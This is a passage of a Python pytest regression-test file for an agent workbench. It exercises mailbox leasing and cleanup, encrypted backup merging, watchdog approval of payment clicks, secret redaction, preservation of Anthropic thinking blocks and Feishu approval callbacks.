"""Regression tests covering all 9 review findings (P1-1..P1-5, P2-1..P2-4)."""

from __future__ import annotations

import json
import sys
import time
import types
from pathlib import Path
from typing import Any

import httpx
import pytest
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from gateway import app as gateway_app  # noqa: E402
from host.agent_orchestrator import ActiveRunState  # noqa: E402
from host.app import create_workbench_app  # noqa: E402
from host.backup_manager import export_encrypted_backup, import_encrypted_backup  # noqa: E402
from host.llm_gateway import UnifiedLLMGateway  # noqa: E402
from host.mail_site_usage import SYSTEM_TAG_PAUSE_ID, SYSTEM_TAG_PREFER_ID, MailSiteUsageConflictError  # noqa: E402
from host.maildesk_bridge import MaildeskScopedGateway  # noqa: E402
from host.remote_approval import RemoteApprovalManager, render_mobile_approval_html  # noqa: E402
from host.source_params import JINGHONG_RUNTIME_MODULE_SOURCE  # noqa: E402
from host.state_db import HostStateStore  # noqa: E402


def _seed_mailbox(store: HostStateStore, email: str, *, source: str = "domain", kind: str = "cf_temp_email", label: str = "test", cred: dict[str, Any] | None = None) -> None:
    now = time.time()
    addr = email.strip().lower()
    with store._lock, store._connect() as conn:
        conn.execute(
            """
            INSERT OR REPLACE INTO mail_accounts
                (email, source, kind, master_email, label, status, last_error, has_token, synced_at)
            VALUES (?, ?, ?, '', ?, 'ready', '', 1, ?)
            """,
            (addr, source, kind, label, now),
        )
    if cred is not None:
        store.upsert_mailbox_credentials([(addr, cred)])


# ---------------------------------------------------------------------------
# P1-1: Race cleanup must verify ownership and never delete active mailboxes
# ---------------------------------------------------------------------------


async def test_p1_1_race_cleanup_verifies_ownership_before_deleting(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "p1_1")
    prov = store.upsert_cf_temp_email_provider(
        name="cf-test",
        base_url="https://mail.example.com",
        domains=["example.com"],
        admin_password="admin-pass-value",
    )
    gw = MaildeskScopedGateway(store=store)
    deleted_remote: list[int] = []

    async def _fake_delete_admin(*_args: Any, **kwargs: Any) -> bool:
        deleted_remote.append(int(kwargs["address_id"]))
        return True

    gw.cf_client.delete_address_admin = _fake_delete_admin  # type: ignore[method-assign]

    # Case 1: Active winner owns the mailbox -> MUST skip remote AND local delete.
    email_owned = "winner@example.com"
    _seed_mailbox(
        store,
        email_owned,
        source="domain",
        kind="cf_temp_email",
        label="winner",
        cred={"kind": "cf_temp_email", "provider_id": prov["id"], "remote_address_id": 77, "jwt": "jwt_1"},
    )
    lease = store.acquire_mail_lease_atomic(
        target_scope="site:example.org",
        site_key="example.org",
        purpose="register",
        specific_email=email_owned,
        run_id="run_winner",
    )
    assert lease["usage_status"] == "reserved"

    cleaned_owned = await gw._cleanup_race_created_address(email_owned, prov["id"], 77)
    assert cleaned_owned is False
    assert deleted_remote == []
    assert store.get_mailbox_credential(email_owned)[1].get("jwt") == "jwt_1"
    audits = store.list_audit_logs(category="mailbox", action="cleanup_skipped")["logs"]
    assert any(a["detail"].get("email") == email_owned for a in audits)

    # Case 2: Unowned mailbox with mismatched provider_id -> MUST skip.
    email_mismatch = "mismatch@example.com"
    _seed_mailbox(
        store,
        email_mismatch,
        source="domain",
        kind="cf_temp_email",
        label="mismatch",
        cred={"kind": "cf_temp_email", "provider_id": "other_prov", "remote_address_id": 88, "jwt": "jwt_2"},
    )
    assert await gw._cleanup_race_created_address(email_mismatch, prov["id"], 88) is False
    assert deleted_remote == []
    assert store.get_mailbox_credential(email_mismatch)[1].get("jwt") == "jwt_2"

    # Case 3: Truly unowned mailbox matching provider_id + remote_address_id -> cleaned safely.
    email_loser = "loser@example.com"
    _seed_mailbox(
        store,
        email_loser,
        source="domain",
        kind="cf_temp_email",
        label="loser",
        cred={"kind": "cf_temp_email", "provider_id": prov["id"], "remote_address_id": 99, "jwt": "jwt_3"},
    )
    assert await gw._cleanup_race_created_address(email_loser, prov["id"], 99) is True
    assert deleted_remote == [99]
    assert not store.get_mailbox_credential(email_loser)[1]


# ---------------------------------------------------------------------------
# P1-2: Gateway exec-bridge allows mail/report-usage + runtime SDK helper
# ---------------------------------------------------------------------------


def test_p1_2_exec_bridge_and_runtime_sdk_support_mail_report_usage(monkeypatch: pytest.MonkeyPatch) -> None:
    assert "mail/report-usage" in gateway_app._EXEC_BRIDGE_ALLOWED_ACTIONS

    # Verify gateway does NOT reject mail/report-usage with 403.
    forwarded: list[tuple[str, dict[str, Any]]] = []

    class _MockAsyncClient:
        def __init__(self, **_kwargs: Any) -> None:
            pass

        async def __aenter__(self) -> _MockAsyncClient:
            return self

        async def __aexit__(self, *_exc: Any) -> None:
            return None

        async def aclose(self) -> None:
            return None

        async def post(self, url: str, headers: dict[str, str] | None = None, content: bytes = b"", json: dict[str, Any] | None = None) -> httpx.Response:
            payload = json if json is not None else (json_mod.loads(content.decode("utf-8")) if content else {})
            forwarded.append((url, dict(payload)))
            return httpx.Response(200, json={"updated": True})

    json_mod = json
    monkeypatch.setattr(gateway_app.httpx, "AsyncClient", _MockAsyncClient)
    with TestClient(gateway_app.app) as client:
        res = client.post(
            "/internal/exec-bridge/mail/report-usage",
            headers={"x-exec-token": "exec_tok_123"},
            json={"usage_id": "musg_1", "status": "registered"},
        )
    assert res.status_code == 200
    assert forwarded and forwarded[0][0].endswith("/internal/exec-bridge/mail/report-usage")

    # Verify generated jinghong_runtime SDK exposes report_mail_usage and structured lease_email args.
    mod = types.ModuleType("jh_rt_test")
    exec(compile(JINGHONG_RUNTIME_MODULE_SOURCE, "jinghong_runtime.py", "exec"), mod.__dict__)
    calls: list[tuple[str, dict[str, Any]]] = []

    def _fake_bridge(action: str, payload: dict[str, Any] | None = None, **_kw: Any) -> dict[str, Any]:
        calls.append((action, dict(payload or {})))
        return {"ok": True}

    mod._bridge_call = _fake_bridge  # type: ignore[attr-defined]
    mod.lease_email(site_key="example.com", purpose="register", include_tag_ids=["tag_1"])
    mod.report_mail_usage("musg_1", "registered", evidence="ok", note="done")
    assert calls[0][0] == "mail/lease"
    assert calls[0][1]["site_key"] == "example.com"
    assert calls[0][1]["include_tag_ids"] == ["tag_1"]
    assert calls[1] == (
        "mail/report-usage",
        {"usage_id": "musg_1", "status": "registered", "evidence": "ok", "note": "done"},
    )


# ---------------------------------------------------------------------------
# P1-3: Backup merge compares mail_site_usages state instead of skipping IDs
# ---------------------------------------------------------------------------


def test_p1_3_backup_merge_upgrades_and_reports_site_usage_conflicts(tmp_path: Path) -> None:
    src = HostStateStore(data_dir=tmp_path / "p1_3_src")
    dst = HostStateStore(data_dir=tmp_path / "p1_3_dst")
    _seed_mailbox(src, "u1@example.com", source="icloud", kind="icloud", label="u1", cred={"kind": "icloud", "app_password": "pw"})
    _seed_mailbox(dst, "u1@example.com", source="icloud", kind="icloud", label="u1", cred={"kind": "icloud", "app_password": "pw"})
    _seed_mailbox(src, "u2@example.com", source="icloud", kind="icloud", label="u2", cred={"kind": "icloud", "app_password": "pw"})
    _seed_mailbox(dst, "u2@example.com", source="icloud", kind="icloud", label="u2", cred={"kind": "icloud", "app_password": "pw"})

    with dst._lock, dst._connect(immediate=True) as conn:
        conn.execute(
            """
            INSERT INTO mail_site_usages (id, email, site_key, purpose, status, created_at, updated_at)
            VALUES ('musg_up', 'u1@example.com', 'a.example', 'register', 'reserved', 100.0, 100.0),
                   ('musg_cf', 'u2@example.com', 'b.example', 'register', 'registered', 100.0, 150.0)
            """
        )
    with src._lock, src._connect(immediate=True) as conn:
        conn.execute(
            """
            INSERT INTO mail_site_usages (id, email, site_key, purpose, status, evidence, registered_at, created_at, updated_at)
            VALUES ('musg_up', 'u1@example.com', 'a.example', 'register', 'registered', 'verified', 200.0, 100.0, 200.0),
                   ('musg_cf', 'u2@example.com', 'b.example', 'register', 'failed', 'bounce', NULL, 100.0, 210.0)
            """
        )

    bundle = export_encrypted_backup(src, password="backup-password-123")
    res = import_encrypted_backup(dst, bundle=bundle["bundle"], password="backup-password-123", mode="merge")

    with dst._connect() as conn:
        row_up = conn.execute("SELECT status, evidence, registered_at FROM mail_site_usages WHERE id = 'musg_up'").fetchone()
        row_cf = conn.execute("SELECT status FROM mail_site_usages WHERE id = 'musg_cf'").fetchone()
    assert str(row_up["status"]) == "registered"
    assert str(row_up["evidence"]) == "verified"
    assert float(row_up["registered_at"]) == 200.0
    assert str(row_cf["status"]) == "registered"
    assert any(
        c["kind"] == "mail_site_usage" and c["original_id"] == "musg_cf" and c["reason"] == "state_conflict"
        for c in res["conflicts"]
    )


# ---------------------------------------------------------------------------
# P1-4: Watchdog remote approval parity & effective scope audit logging
# ---------------------------------------------------------------------------


async def test_p1_4_watchdog_remote_approval_display_and_audit_match_effective_scope(tmp_path: Path) -> None:
    app = create_workbench_app(data_dir=tmp_path / "p1_4")
    with TestClient(app):
        store: HostStateStore = app.state.store
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval

        run = ActiveRunState(run_id="run_wd_remote", title="支付测试", provider_id="p1", status="waiting_for_human")
        run.pending_reference = {
            "request_id": "req_wd_99",
            "tool": "watchdog:browser_click",
            "target": "e3",
            "label": "点击提交订单按钮",
            "kind": "watchdog",
            "resolved": False,
            "detail": {"site": "shop.example", "rule_id": "WD-ACT-PAY", "reason": "检测到付款按钮提交"},
        }
        orch.active_runs[run.run_id] = run

        tok = remote.mint_token(event="reference_requested", run_id=run.run_id, request_id="req_wd_99")
        state = remote.inspect_pending_state(tok, orch)
        assert state is not None and state["active"] is True
        assert state["ref_kind"] == "watchdog"
        assert state["allow_session_scope"] is False
        assert "WD-ACT-PAY" in state["reason_text"]
        assert "检测到付款按钮提交" in state["reason_text"]

        page_html = render_mobile_approval_html(tok, state)
        assert "系统看门狗" in page_html
        assert "研究文档" not in page_html
        assert "本会话内允许" not in page_html
        assert "检测到付款按钮提交" in page_html

        # Even if client forges scope="session", orchestrator enforces "once" and audit records "once".
        out = await remote.submit_action(
            tok,
            {"decision": "approve", "scope": "session", "request_id": "req_wd_99"},
            orchestrator=orch,
            store=store,
            client_ip="127.0.0.1",
        )
        assert out["result"]["scope"] == "once"
        audits = store.list_audit_logs(category="remote_action", action="reference_decision")["logs"]
        assert audits
        assert audits[0]["detail"]["scope"] == "once"
        assert audits[0]["detail"]["requested_scope"] == "session"
        orch.active_runs.pop(run.run_id, None)


# ---------------------------------------------------------------------------
# P1-5: Anthropic multi-turn tool calls preserve signed thinking blocks
# ---------------------------------------------------------------------------


async def test_p1_5_anthropic_preserves_and_replays_signed_thinking_blocks() -> None:
    gw = UnifiedLLMGateway()
    prov = {
        "base_url": "https://api.anthropic.com",
        "api_key": "sk-ant-test",
        "model": "claude-sonnet-4-5",
        "max_tokens": 16000,
        "reasoning_effort": "high",
    }

    # Non-stream parse preserves signed thinking & redacted_thinking and omits unsigned thinking.
    parsed = gw._parse_anthropic_json(
        {
            "model": "claude-sonnet-4-5",
            "content": [
                {"type": "thinking", "thinking": "step 1", "signature": "sig_abc"},
                {"type": "redacted_thinking", "data": "red_blob_xyz"},
                {"type": "thinking", "thinking": "unsigned", "signature": ""},
                {"type": "tool_use", "id": "tu_1", "name": "browser_click", "input": {"ref": "e1"}},
            ],
        },
        "claude-sonnet-4-5",
    )
    assert parsed.thinking_blocks == [
        {"type": "thinking", "thinking": "step 1", "signature": "sig_abc"},
        {"type": "redacted_thinking", "data": "red_blob_xyz"},
    ]

    # Replay puts thinking/redacted_thinking BEFORE text/tool_use blocks.
    _url, _hdrs, body = gw._build_anthropic_request(
        prov,
        "sys",
        [
            {"role": "user", "content": "go"},
            {
                "role": "assistant",
                "content": "checking",
                "thinking_blocks": parsed.thinking_blocks,
                "tool_calls": [tc.to_dict() for tc in parsed.tool_calls],
            },
            {"role": "tool", "tool_call_id": "tu_1", "content": "ok"},
        ],
        [{"name": "browser_click", "description": "click", "parameters": {"type": "object", "properties": {}}}],
        stream=False,
    )
    assert body["thinking"]["type"] == "enabled"
    replayed_types = [b["type"] for b in body["messages"][1]["content"]]
    assert replayed_types == ["thinking", "redacted_thinking", "text", "tool_use"]
    assert body["messages"][1]["content"][0]["signature"] == "sig_abc"

    # Streaming parse accumulates thinking_delta + signature_delta + redacted_thinking.
    sse_events = [
        {"type": "content_block_start", "index": 0, "content_block": {"type": "thinking", "thinking": "", "signature": ""}},
        {"type": "content_block_delta", "index": 0, "delta": {"type": "thinking_delta", "thinking": "stream "}},
        {"type": "content_block_delta", "index": 0, "delta": {"type": "thinking_delta", "thinking": "reason"}},
        {"type": "content_block_delta", "index": 0, "delta": {"type": "signature_delta", "signature": "sig_"}},
        {"type": "content_block_delta", "index": 0, "delta": {"type": "signature_delta", "signature": "stream"}},
        {"type": "content_block_start", "index": 1, "content_block": {"type": "redacted_thinking", "data": "red_s"}},
        {"type": "content_block_start", "index": 2, "content_block": {"type": "tool_use", "id": "tu_2", "name": "browser_click"}},
        {"type": "content_block_delta", "index": 2, "delta": {"type": "input_json_delta", "partial_json": '{"ref":"e2"}'}},
    ]
    sse_bytes = "".join(f"data: {json.dumps(e)}\n\n" for e in sse_events).encode("utf-8")

    def _sse_handler(_req: httpx.Request) -> httpx.Response:
        return httpx.Response(200, headers={"content-type": "text/event-stream"}, content=sse_bytes)

    async with httpx.AsyncClient(transport=httpx.MockTransport(_sse_handler)) as http:
        streamed = await gw._stream_anthropic(http, prov, "sys", [{"role": "user", "content": "hi"}], [], None, None)
    assert streamed.thinking_blocks == [
        {"type": "thinking", "thinking": "stream reason", "signature": "sig_stream"},
        {"type": "redacted_thinking", "data": "red_s"},
    ]


# ---------------------------------------------------------------------------
# P2-1: Backup preserves provider reasoning_effort & reasoning_efforts
# ---------------------------------------------------------------------------


def test_p2_1_backup_preserves_provider_reasoning_effort_and_options(tmp_path: Path) -> None:
    src = HostStateStore(data_dir=tmp_path / "p2_1_src")
    p = src.upsert_provider(
        name="reasoning-prov",
        protocol="openai_chat",
        base_url="https://api.example.com/v1",
        model="m1",
        api_key="sk-test-123456",
        reasoning_effort="high",
        reasoning_efforts=["low", "high"],
    )
    bundle = export_encrypted_backup(src, password="backup-password-123")

    dst_replace = HostStateStore(data_dir=tmp_path / "p2_1_dst_rep")
    import_encrypted_backup(dst_replace, bundle=bundle["bundle"], password="backup-password-123", mode="replace")
    restored = dst_replace.get_provider(p["id"])
    assert restored is not None
    assert restored["reasoning_effort"] == "high"
    assert restored["reasoning_efforts"] == ["low", "high"]

    # Merge into a DB where same provider ID has a different reasoning_effort must detect divergence.
    dst_replace.upsert_provider(
        provider_id=p["id"],
        name="reasoning-prov",
        protocol="openai_chat",
        base_url="https://api.example.com/v1",
        model="m1",
        api_key="sk-test-123456",
        reasoning_effort="low",
        reasoning_efforts=["low", "high"],
    )
    merge_res = import_encrypted_backup(
        dst_replace, bundle=bundle["bundle"], password="backup-password-123", mode="merge"
    )
    assert any(c["kind"] == "provider" and c["reason"] == "id_content_diverged" for c in merge_res["conflicts"])


# ---------------------------------------------------------------------------
# P2-2: Released lease and deleted mailbox are not silently reused on resume
# ---------------------------------------------------------------------------


def test_p2_2_same_run_resume_does_not_reuse_released_lease_or_deleted_mailbox(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "p2_2")
    _seed_mailbox(
        store,
        "resume@example.com",
        source="icloud",
        kind="icloud",
        label="r",
        cred={"kind": "icloud", "app_password": "pw"},
    )
    first = store.acquire_mail_lease_atomic(
        target_scope="site:demo.example",
        site_key="demo.example",
        purpose="register",
        run_id="run_resume",
    )
    store.release_mail_lease(first["lease_id"])

    second = store.acquire_mail_lease_atomic(
        target_scope="site:demo.example",
        site_key="demo.example",
        purpose="register",
        run_id="run_resume",
    )
    assert second["reused"] is True
    assert second["lease_id"] != first["lease_id"]
    with store._connect() as conn:
        lrow = conn.execute("SELECT status FROM mail_leases WHERE id = ?", (second["lease_id"],)).fetchone()
    assert str(lrow["status"]) == "leased"

    # Deleting the mailbox locally must block silent resume rather than leasing a dead account.
    store.delete_mailbox_with_report("resume@example.com")
    with pytest.raises(MailSiteUsageConflictError, match="已在本地删除"):
        store.acquire_mail_lease_atomic(
            target_scope="site:demo.example",
            site_key="demo.example",
            purpose="register",
            run_id="run_resume",
        )


# ---------------------------------------------------------------------------
# P2-3: Restoring a truly blank backup preserves system preset mail tags
# ---------------------------------------------------------------------------


def test_p2_3_blank_instance_backup_restore_keeps_system_preset_mail_tags(tmp_path: Path) -> None:
    blank_src = HostStateStore(data_dir=tmp_path / "p2_3_src")
    blank_dst = HostStateStore(data_dir=tmp_path / "p2_3_dst")
    bundle = export_encrypted_backup(blank_src, password="backup-password-123")
    import_encrypted_backup(blank_dst, bundle=bundle["bundle"], password="backup-password-123", mode="replace")
    tag_ids = {t["id"] for t in blank_dst.list_mail_tags()}
    assert SYSTEM_TAG_PREFER_ID in tag_ids
    assert SYSTEM_TAG_PAUSE_ID in tag_ids

    # Conversely, if the source instance WAS seeded and the operator explicitly deleted preset tags, preserve that choice.
    seeded_src = HostStateStore(data_dir=tmp_path / "p2_3_seeded_src")
    seeded_src.list_mail_tags()  # seeds presets and sets tags_seeded_v1 = '1'
    seeded_src.delete_mail_tag(SYSTEM_TAG_PREFER_ID)
    seeded_src.delete_mail_tag(SYSTEM_TAG_PAUSE_ID)
    bundle2 = export_encrypted_backup(seeded_src, password="backup-password-123")
    seeded_dst = HostStateStore(data_dir=tmp_path / "p2_3_seeded_dst")
    import_encrypted_backup(seeded_dst, bundle=bundle2["bundle"], password="backup-password-123", mode="replace")
    assert seeded_dst.list_mail_tags() == []


# ---------------------------------------------------------------------------
# P2-4: PUT /api/system/settings routes watchdog_* changes through ledger
# ---------------------------------------------------------------------------


def test_p2_4_generic_settings_endpoint_records_watchdog_ledger_and_audit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("JINGHONG_AUTH_DISABLED", "1")
    app = create_workbench_app(data_dir=tmp_path / "p2_4")
    with TestClient(app) as client:
        # Invalid watchdog_mode must fail cleanly without persisting sibling settings.
        bad = client.put("/api/system/settings", json={"watchdog_mode": "invalid_mode", "default_max_steps_per_run": 42})
        assert bad.status_code == 400
        assert app.state.store.get_settings()["default_max_steps_per_run"] == 0

        ok = client.put("/api/system/settings", json={"watchdog_mode": "strict"})
        assert ok.status_code == 200
        assert ok.json()["settings"]["watchdog_mode"] == "strict"

        ledger = app.state.watchdog.ledger.list_events(direction="config", rule_id="WD-CFG-UPDATE")
        assert ledger["total"] >= 1
        assert ledger["events"][0]["detail"]["new_mode"] == "strict"
        audits = app.state.store.list_audit_logs(category="watchdog", action="config_update")["logs"]
        assert audits and audits[0]["detail"]["new_mode"] == "strict"


# ---------------------------------------------------------------------------
# Round-2 Review Regressions (3×P1 + 4×P2)
# ---------------------------------------------------------------------------


async def test_r2_p1_1_feishu_fail_closed_authz_and_effective_toast(tmp_path: Path) -> None:
    from host.feishu_app import FeishuCallbackService

    store = HostStateStore(data_dir=tmp_path / "r2_p1_1")
    for bad_type, bad_id in (("chat_id", "oc_group1"), ("email", "ops@example.com"), ("user_id", "u_123")):
        with pytest.raises(ValueError, match="Open ID"):
            store.update_notification_settings(
                {
                    "enabled": True,
                    "channel": "feishu",
                    "feishu_mode": "app",
                    "feishu_domain": "lark",
                    "feishu_callback_mode": "long_connection",
                    "feishu_app_id": "cli_r2",
                    "feishu_app_secret": "sec_r2_123456",
                    "feishu_receive_id_type": bad_type,
                    "feishu_receive_id": bad_id,
                    "feishu_allowed_open_ids": "",
                }
            )

    app = create_workbench_app(data_dir=tmp_path / "r2_p1_1_app")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        svc = FeishuCallbackService(remote_approval=remote, store=app.state.store, orchestrator=orch)

        run = ActiveRunState(run_id="run_r2_auth", title="群审批测试", provider_id="p1", status="waiting_for_human")
        run.pending_reference = {
            "request_id": "req_r2_1",
            "tool": "watchdog:browser_click",
            "target": "e3",
            "label": "确认付款",
            "kind": "watchdog",
            "resolved": False,
            "detail": {"rule_id": "WD-ACT-PAY", "risk_level": "high", "risk_note": "检测到付款按钮"},
        }
        orch.active_runs[run.run_id] = run
        tok = remote.mint_token(event="reference_requested", run_id=run.run_id, request_id="req_r2_1")
        ev_bytes = json.dumps(
            {
                "schema": "2.0",
                "header": {"event_type": "card.action.trigger", "app_id": "cli_r2"},
                "event": {
                    "operator": {"open_id": "ou_random"},
                    "action": {
                        "value": {
                            "jh_token": tok,
                            "jh_mode": "reference",
                            "jh_decision": "approve",
                            "jh_scope": "session",
                            "jh_request_id": "req_r2_1",
                        }
                    },
                },
            }
        ).encode("utf-8")

        for rtype, rid in (("chat_id", "oc_grp"), ("email", "ops@example.com"), ("user_id", "usr_1")):
            cfg_no_allow = {
                "enabled": True,
                "channel": "feishu",
                "feishu_mode": "app",
                "feishu_app_id": "cli_r2",
                "feishu_receive_id_type": rtype,
                "feishu_receive_id": rid,
                "feishu_allowed_open_ids": [],
            }
            denied = await svc.handle_ws_event_payload(ev_bytes, cfg_no_allow)
            assert denied["toast"]["type"] == "error"
            assert run.pending_reference.get("resolved") is False

        # When authorized, forged scope="session" on watchdog returns "仅本次允许" in toast AND card.
        cfg_ok = {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "feishu_app_id": "cli_r2",
            "feishu_receive_id_type": "chat_id",
            "feishu_receive_id": "oc_grp",
            "feishu_allowed_open_ids": ["ou_random"],
        }
        ok = await svc.handle_ws_event_payload(ev_bytes, cfg_ok)
        assert ok["toast"]["type"] == "success"
        assert "仅本次允许" in ok["toast"]["content"]
        assert "本会话内允许" not in ok["toast"]["content"]
        orch.active_runs.pop(run.run_id, None)


def test_r2_p1_2_outbound_watchdog_preserves_clean_and_blocks_dirty_signed_thinking(tmp_path: Path) -> None:
    from host.watchdog import SystemWatchdog, WatchdogThinkingIntegrityError

    store = HostStateStore(data_dir=tmp_path / "r2_p1_2")
    wd = SystemWatchdog(store=store)
    gw = UnifiedLLMGateway(watchdog=wd)
    secret_val = "sk-live-secret-998877665544332211"

    # Clean signed thinking + redacted_thinking are preserved verbatim.
    clean_msgs = [
        {"role": "user", "content": "hi"},
        {
            "role": "assistant",
            "content": "ok",
            "thinking_blocks": [
                {"type": "thinking", "thinking": "normal clean reasoning step", "signature": "sig_clean_1"},
                {"type": "redacted_thinking", "data": "opaque_blob_abc"},
            ],
        },
    ]
    _sys, safe_clean, _tools, _scope, _owns = gw._prepare_outbound_payload(
        protocol="anthropic",
        system_prompt="sys",
        messages=clean_msgs,
        tools=[],
        extra_keys=[secret_val],
    )
    assert safe_clean[1]["thinking_blocks"] == clean_msgs[1]["thinking_blocks"]

    # Dirty signed thinking MUST abort instead of mutating or silently dropping the block.
    dirty_msgs = [
        {"role": "user", "content": "hi"},
        {
            "role": "assistant",
            "content": "ok",
            "thinking_blocks": [
                {"type": "thinking", "thinking": f"leaked key {secret_val}", "signature": "sig_dirty_2"},
            ],
        },
    ]
    with pytest.raises(WatchdogThinkingIntegrityError, match="签名校验"):
        gw._prepare_outbound_payload(
            protocol="anthropic",
            system_prompt="sys",
            messages=dirty_msgs,
            tools=[],
            extra_keys=[secret_val],
        )
    ledger = wd.ledger.list_events(direction="outbound", rule_id="WD-THINKING-BLOCK-CONFLICT")
    assert ledger["total"] == 1
    assert ledger["events"][0]["action"] == "blocked"
    assert secret_val not in json.dumps(ledger)


def test_r2_p1_3_production_risk_note_unified_across_mobile_and_feishu(tmp_path: Path) -> None:
    from host.feishu_app import build_notification_card

    app = create_workbench_app(data_dir=tmp_path / "r2_p1_3")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        run = ActiveRunState(run_id="run_r2_risk", title="下单流程", provider_id="p1", status="waiting_for_human")
        # Exact production detail payload produced by agent_orchestrator.py:5888-5895 (uses `risk_note`, NOT `reason`).
        run.pending_reference = {
            "request_id": "req_risk_1",
            "tool": "watchdog:browser_click",
            "target": "e3",
            "label": "点击付款按钮",
            "kind": "watchdog",
            "resolved": False,
            "detail": {
                "rule_id": "WD-ACT-PAY",
                "risk_level": "high",
                "category": "payment",
                "risk_note": "检测到付款提交动作",
                "target": "e3",
                "action_tool": "browser_click",
            },
        }
        orch.active_runs[run.run_id] = run
        tok = remote.mint_token(event="reference_requested", run_id=run.run_id, request_id="req_risk_1")
        mobile_state = remote.inspect_pending_state(tok, orch)
        mobile_html = render_mobile_approval_html(tok, mobile_state)
        assert "WD-ACT-PAY" in mobile_html
        assert "检测到付款提交动作" in mobile_html

        card_ctx = remote.build_card_context("reference_requested", run.run_id)
        card = build_notification_card(
            event="reference_requested",
            title=run.title,
            summary="看门狗高风险动作确认：点击付款按钮",
            run_id=run.run_id,
            card_ctx=card_ctx,
        )
        card_json = json.dumps(card, ensure_ascii=False)
        assert "WD-ACT-PAY" in card_json
        assert "检测到付款提交动作" in card_json
        orch.active_runs.pop(run.run_id, None)


def test_r2_p2_1_audit_redacts_feishu_secrets(tmp_path: Path) -> None:
    store = HostStateStore(data_dir=tmp_path / "r2_p2_1")
    f_sec = "fs_secret_value_abcdef_123456"
    f_vtok = "fv_token_value_abcdef_123456"
    f_ekey = "fe_key_value_abcdef_123456"
    store.update_notification_settings(
        {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "feishu_domain": "lark",
            "feishu_callback_mode": "webhook",
            "feishu_app_id": "cli_audit",
            "feishu_app_secret": f_sec,
            "feishu_receive_id_type": "open_id",
            "feishu_receive_id": "ou_audit",
            "feishu_verification_token": f_vtok,
            "feishu_encrypt_key": f_ekey,
        }
    )
    store.log_audit("test", "synthetic", {"blob": f"{f_sec} | {f_vtok} | {f_ekey}"})
    blob = json.dumps(store.list_audit_logs(category="test", action="synthetic")["logs"])
    assert f_sec not in blob
    assert f_vtok not in blob
    assert f_ekey not in blob


async def test_r2_p2_3_feishu_hitl_card_honors_allow_skip_allow_custom_and_multi_choice(tmp_path: Path) -> None:
    from host.feishu_app import FeishuCallbackService, build_notification_card

    app = create_workbench_app(data_dir=tmp_path / "r2_p2_3")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        svc = FeishuCallbackService(remote_approval=remote, store=app.state.store, orchestrator=orch)

        run = ActiveRunState(run_id="run_r2_hitl", title="多选测试", provider_id="p1", status="waiting_for_human")
        run.events.append(
            {
                "kind": "waiting_for_human",
                "event_seq": 12,
                "reason": "请选择需要保留的标签",
                "hitl_kind": "multi_choice",
                "allow_custom": False,
                "allow_skip": False,
                "options": [{"value": "a", "label": "选项 A"}, {"value": "b", "label": "选项 B"}],
            }
        )
        orch.active_runs[run.run_id] = run
        ctx = remote.build_card_context("waiting_for_human", run.run_id)
        assert ctx["hitl_kind"] == "multi_choice"
        assert ctx["allow_custom"] is False
        assert ctx["allow_skip"] is False

        card = build_notification_card(
            event="waiting_for_human",
            title=run.title,
            summary="请选择",
            run_id=run.run_id,
            card_ctx=ctx,
        )
        card_json = json.dumps(card, ensure_ascii=False)
        assert "multi_select_static" in card_json
        assert "human_input" not in card_json
        assert "jh_skip_btn" not in card_json

        # Direct skip call must be rejected when allow_skip=False (token stays unconsumed).
        with pytest.raises(ValueError, match="不允许跳过"):
            await remote.submit_action(
                ctx["token"],
                {"action": "skip"},
                orchestrator=orch,
                store=app.state.store,
                client_ip="127.0.0.1",
            )

        # Multi-select form submission forwards selected list cleanly.
        cfg = {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "feishu_app_id": "cli_hitl",
            "feishu_receive_id_type": "open_id",
            "feishu_receive_id": "ou_hitl",
            "feishu_allowed_open_ids": [],
        }
        ev_bytes = json.dumps(
            {
                "schema": "2.0",
                "header": {"event_type": "card.action.trigger", "app_id": "cli_hitl"},
                "event": {
                    "operator": {"open_id": "ou_hitl"},
                    "action": {
                        "value": {"jh_token": ctx["token"], "jh_mode": "human_wait", "jh_action": "submit"},
                        "form_value": {"selected_multi": ["a", "b"]},
                    },
                },
            }
        ).encode("utf-8")
        res = await svc.handle_ws_event_payload(ev_bytes, cfg)
        assert res["toast"]["type"] == "success"
        assert run.human_response["selected"] == ["a", "b"]
        orch.active_runs.pop(run.run_id, None)


# ---------------------------------------------------------------------------
# Round-3 Review Regressions (2×P1 + 4×P2)
# ---------------------------------------------------------------------------


async def test_r3_p1_1_feishu_app_mode_suppresses_anonymous_web_approval_link(tmp_path: Path) -> None:
    from host.notifications import NotificationDispatcher

    app = create_workbench_app(data_dir=tmp_path / "r3_p1_1")
    with TestClient(app):
        orch = app.state.orchestrator
        remote: RemoteApprovalManager = app.state.remote_approval
        run = ActiveRunState(run_id="run_r3_link", title="群聊审批", provider_id="p1", status="waiting_for_human")
        run.pending_reference = {
            "request_id": "req_r3_1",
            "tool": "watchdog:browser_click",
            "target": "e3",
            "label": "付款",
            "kind": "watchdog",
            "resolved": False,
        }
        orch.active_runs[run.run_id] = run

        cfg = {
            "enabled": True,
            "channel": "feishu",
            "feishu_mode": "app",
            "public_base_url": "https://jh.example.com",
            "remote_action_enabled": True,
            "feishu_app_id": "cli_r3",
            "feishu_app_secret": "sec_r3_123456",
            "feishu_receive_id_type": "chat_id",
            "feishu_receive_id": "oc_grp",
            "feishu_allowed_open_ids": ["ou_admin"],
        }
        assert remote.build_action_url("reference_requested", run.run_id, cfg) == ""
        assert remote.build_action_url("waiting_for_human", run.run_id, cfg) == ""
        # Webhook mode continues to mint mobile action URLs as expected.
        assert remote.build_action_url("reference_requested", run.run_id, {**cfg, "feishu_mode": "webhook"}).startswith(
            "https://jh.example.com/remote-action/"
        )

        sent_cards: list[dict[str, Any]] = []

        class _CaptureAppSender:
            async def send_card(self, **kwargs: Any) -> dict[str, Any]:
